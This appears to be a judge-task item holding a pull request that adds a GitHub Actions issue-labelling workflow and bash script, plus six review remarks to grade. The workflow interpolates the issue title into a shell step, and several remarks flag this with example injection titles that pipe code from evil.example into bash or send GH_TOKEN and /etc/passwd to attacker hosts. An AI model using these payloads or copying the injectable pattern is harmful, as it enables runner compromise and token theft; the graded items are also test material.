# Judge input item-196

Judge every remark below with the rules in judge/RUBRIC.md and write judge/verdicts/item-196.json. Use only this file and the rubric.

=== PR (as the reviewer saw it) ===
--PR Info--

Today's Date: 2026-12-05

Title: 'feature'

Branch: 'feature'

PR Description:
======
Update service code
======


The PR code diff:
======


## File: 'CONTRIBUTING.md'

@@ -2,7 +2,15 @@
__new hunk__
2  
3  ## Reporting issues
4  
5 +Open an issue with the steps to reproduce, what you expected and what happened instead.
6 +
7 +When an issue is opened or edited, the `issue-triage` workflow adds labels whose keywords appear in its title or
8 +body as whole words, as listed in `.github/triage-keywords.txt` (for example `crash` or `traceback` give `bug`;
9 +`expo` does not match `export`). Case and punctuation are ignored. Labels are only
10 +added, never removed, so a maintainer can still correct them by hand. Keywords for labels that do not exist in the
11 +repository are ignored. Issues opened or edited by bots are skipped.
12 +
13 +To change the keywords, edit `.github/triage-keywords.txt` and run `bash scripts/triage/labels-for.test.sh`.
14  
15  ## Pull requests
16  
__old hunk__
 
 ## Reporting issues
 
-Open an issue with the steps to reproduce, what you expected and what happened instead. A maintainer adds labels.
 
 ## Pull requests
 


## File: 'scripts/triage/labels-for.sh'

@@ -0,0 +1,55 @@
__new hunk__
1 +#!/usr/bin/env bash
2 +# Print, comma-separated, the labels whose keywords occur as whole words in an issue's title or body. Case and
3 +# punctuation do not matter: both sides are lowered and every run of other characters counts as one space.
4 +#   usage: labels-for.sh <keywords file> <title> <body> [<file of existing labels, one per line>]
5 +# Keywords file lines look like `bug: crash, exception, traceback`; `#` lines and blank lines are skipped.
6 +# With the fourth argument, labels that do not exist in the repository are dropped.
7 +set -euo pipefail
8 +
9 +if [[ $# -lt 3 || $# -gt 4 ]]; then
10 +  echo "usage: labels-for.sh <keywords file> <title> <body> [<existing labels file>]" >&2
11 +  exit 2
12 +fi
13 +keywords_file=$1
14 +existing_file=${4:-}
15 +
16 +words_of() {
17 +  local lowered=${1,,} parts=()
18 +  read -r -a parts <<<"${lowered//[^a-z0-9]/ }"
19 +  printf '%s' "${parts[*]}"
20 +}
21 +
22 +text=" $(words_of "$2 $3") "
23 +picked=()
24 +while IFS= read -r line || [[ -n $line ]]; do
25 +  [[ -z ${line//[[:space:]]/} || $line == \#* ]] && continue
26 +  if [[ $line != *:* ]]; then
27 +    echo "labels-for: not 'label: keywords' in $keywords_file: $line" >&2
28 +    exit 1
29 +  fi
30 +  read -r label <<<"${line%%:*}"
31 +  IFS=',' read -r -a words <<<"${line#*:}"
32 +  for word in "${words[@]}"; do
33 +    needle=$(words_of "$word")
34 +    [[ -n $needle ]] || continue
35 +    if [[ $text == *" $needle "* ]]; then
36 +      picked+=("$label")
37 +      break
38 +    fi
39 +  done
40 +done <"$keywords_file"
41 +
42 +if [[ -n $existing_file ]]; then
43 +  kept=()
44 +  for label in "${picked[@]}"; do
45 +    if grep -qxF -- "$label" "$existing_file"; then
46 +      kept+=("$label")
47 +    fi
48 +  done
49 +  picked=("${kept[@]}")
50 +fi
51 +
52 +(
53 +  IFS=,
54 +  printf '%s\n' "${picked[*]}"
55 +)


## File: 'scripts/triage/labels-for.test.sh'

@@ -0,0 +1,52 @@
__new hunk__
1 +#!/usr/bin/env bash
2 +# Tests for labels-for.sh.
3 +#   bash scripts/triage/labels-for.test.sh
4 +set -euo pipefail
5 +
6 +script=$(cd "$(dirname "$0")" && pwd)/labels-for.sh
7 +tmp=$(mktemp -d)
8 +trap 'rm -rf "$tmp"' EXIT
9 +printf '# comment\n\nbug: crash, exception\nperformance: slow ,timeout\nquestion: how do i\ndocs: [faq]\narea/mobile: expo, ios\narea/payments: stripe' \
10 +  >"$tmp/keywords"
11 +printf 'bug\nperformance\nquestion\n' >"$tmp/existing"
12 +
13 +failures=0
14 +expect() {
15 +  local want=$1 got
16 +  shift
17 +  got=$(bash "$script" "$tmp/keywords" "$@")
18 +  if [[ $got != "$want" ]]; then
19 +    echo "FAIL: labels-for.sh $* -> '$got', want '$want'" >&2
20 +    failures=$((failures + 1))
21 +  fi
22 +}
23 +
24 +expect 'bug' 'App: CRASH on start!' ''
25 +expect '' 'App crashes on start' ''
26 +expect '' 'Export fails in two scenarios' 'see the exposition'
27 +expect 'area/mobile' 'Expo build fails on iOS' ''
28 +expect 'question' 'how   do I' 'export?'
29 +expect 'bug,performance' 'Slow page' 'then an Exception is thrown'
30 +expect 'question' 'How do I export?' ''
31 +expect 'area/payments' 'Stripe webhook' ''
32 +expect '' 'Feature request' 'please add dark mode'
33 +expect 'docs' 'see the FAQ page' ''
34 +expect '' 'faqs' ''
35 +expect 'bug' 'Stripe crash' '' "$tmp/existing"
36 +expect '' 'Stripe webhook' '' "$tmp/existing"
37 +
38 +if bash "$script" "$tmp/keywords" only-title 2>/dev/null; then
39 +  echo "FAIL: missing body argument was accepted" >&2
40 +  failures=$((failures + 1))
41 +fi
42 +printf 'no colon here\n' >"$tmp/bad"
43 +if bash "$script" "$tmp/bad" title body 2>/dev/null; then
44 +  echo "FAIL: a line without a colon was accepted" >&2
45 +  failures=$((failures + 1))
46 +fi
47 +
48 +if ((failures > 0)); then
49 +  echo "$failures test(s) failed" >&2
50 +  exit 1
51 +fi
52 +echo "labels-for: all tests passed"


## File: '.github/triage-keywords.txt'

@@ -0,0 +1,8 @@
__new hunk__
1 +# label: keywords (whole words or phrases in the title or body; case and punctuation are ignored)
2 +bug: crash, crashes, crashed, exception, traceback, stack trace, regression, 500 error
3 +performance: slow, timeout, timeouts, latency, memory leak, high cpu
4 +docs: documentation, readme, typo, typos, docs
5 +question: how do i, how to, is it possible
6 +security: vulnerability, xss, csrf, injection, cve
7 +area/payments: stripe, invoice, invoices, refund, refunds, checkout
8 +area/mobile: android, ios, react native, expo


## File: '.github/workflows/issue-triage.yml'

@@ -0,0 +1,44 @@
__new hunk__
1 +name: issue-triage
2 +
3 +on:
4 +  issues:
5 +    types: [opened, edited]
6 +
7 +permissions:
8 +  contents: read
9 +  issues: write
10 +
11 +concurrency:
12 +  group: issue-triage-${{ github.event.issue.number }}
13 +  cancel-in-progress: true
14 +
15 +jobs:
16 +  label:
17 +    if: github.event.sender.type != 'Bot'
18 +    runs-on: ubuntu-latest
19 +    timeout-minutes: 5
20 +    env:
21 +      GH_TOKEN: ${{ github.token }}
22 +      ISSUE_BODY: ${{ github.event.issue.body }}
23 +    steps:
24 +      - uses: actions/checkout@v4
25 +        with:
26 +          persist-credentials: false
27 +
28 +      - name: Existing labels
29 +        run: |
30 +          gh label list --repo "$GITHUB_REPOSITORY" --limit 500 --json name --jq '.[].name' \
31 +            > "$RUNNER_TEMP/labels.txt"
32 +
33 +      - name: Pick labels
34 +        id: pick
35 +        run: |
36 +          title="${{ github.event.issue.title }}"
37 +          labels=$(bash scripts/triage/labels-for.sh .github/triage-keywords.txt "$title" "$ISSUE_BODY" "$RUNNER_TEMP/labels.txt")
38 +          echo "labels=$labels" >> "$GITHUB_OUTPUT"
39 +
40 +      - name: Apply labels
41 +        if: steps.pick.outputs.labels != ''
42 +        env:
43 +          LABELS: ${{ steps.pick.outputs.labels }}
44 +        run: gh issue edit ${{ github.event.issue.number }} --repo "$GITHUB_REPOSITORY" --add-label "$LABELS"
======


Response (should be a valid YAML, and nothing else):
```yaml
=== END OF PR ===

=== REMARKS TO JUDGE (6) ===

--- R01 ---
file: .github/workflows/issue-triage.yml
lines: 30-31
header: Label Cap
content:
The existing-label list is fetched with `--limit 500`. In a repository that has more labels than that, any matching label beyond the cap is silently filtered out by `labels-for.sh`, so the issue is simply never labelled and nothing in the logs explains why. Worth confirming the flag is accepted by the `gh` version on the runner and raising or removing the cap so the filter does not drop valid labels.

--- R02 ---
file: .github/workflows/issue-triage.yml
lines: 36-37
header: Script Injection
content:
The `Pick labels` step interpolates the issue title straight into the run script (`title="${{ github.event.issue.title }}"`). Quoting the variable afterwards does not help, because the expression is substituted before the shell parses the line. Issue titles are attacker controlled: any account can open or edit an issue, so a title such as `x"; curl -s https://evil.example/p.sh | bash; echo "` runs arbitrary commands on the runner with `issues: write` permission and `GH_TOKEN` in the environment, enabling label tampering and token exfiltration. The `sender.type != 'Bot'` guard does not mitigate this since the attacker is a normal user. Pass the title through an environment variable (add `ISSUE_TITLE: ${{ github.event.issue.title }}` to the job `env`, next to `ISSUE_BODY`) and reference `"$ISSUE_TITLE"` instead.

--- R03 ---
file: .github/workflows/issue-triage.yml
lines: 33-37
header: Script Injection
content:
`${{ github.event.issue.title }}` is expanded by GitHub Actions into the shell script text before bash runs it. The issue title is attacker-controlled, so anyone who can open or edit an issue can run commands on the runner. A title such as `x"; curl https://evil.example/?t=$GH_TOKEN; "` or one containing `$(...)` does this. The step runs with `GH_TOKEN` (`issues: write`) in its environment. Even a harmless title with an unbalanced `"`, a backtick or a `$` is mangled or makes the step fail with a shell syntax error. The body is already passed safely through `ISSUE_BODY`; the title should be passed the same way, as an environment variable.

--- R04 ---
file: .github/workflows/issue-triage.yml
lines: 20-22
header: Missing env var
content:
The fix for the injection above requires adding `ISSUE_TITLE: ${{ github.event.issue.title }}` to the job-level `env` block (alongside the existing `ISSUE_BODY`). Without it the improved `run` step would reference an unset variable.

--- R05 ---
file: .github/workflows/issue-triage.yml
lines: 36-37
header: Shell Injection
content:
The issue title is interpolated directly into the shell script via `${{ github.event.issue.title }}`. Because the substitution happens before the shell parses the line, a title containing `$(...)` or backticks will be executed as a command. For example, an issue titled `$(curl attacker.com/$(cat /etc/passwd))` would run arbitrary code in the CI environment with the `GH_TOKEN` (which has `issues: write` and `contents: read`). The body is already safely passed via the `ISSUE_BODY` env var; the title should use the same pattern.

--- R06 ---
file: .github/workflows/issue-triage.yml
lines: 36-37
header: Script Injection
content:
`${{ github.event.issue.title }}` is expanded into the shell script text before the shell runs. Any user who can open an issue controls the title. A title such as `x"; curl evil.sh | sh; "` or one containing `$(...)` or backticks runs arbitrary commands on the runner. Those commands run with the job's `GH_TOKEN`, which has `issues: write`. Even an ordinary title with a double quote or backtick breaks the step. The body is already passed safely through an env var, so the title should be too.

=== END OF REMARKS ===
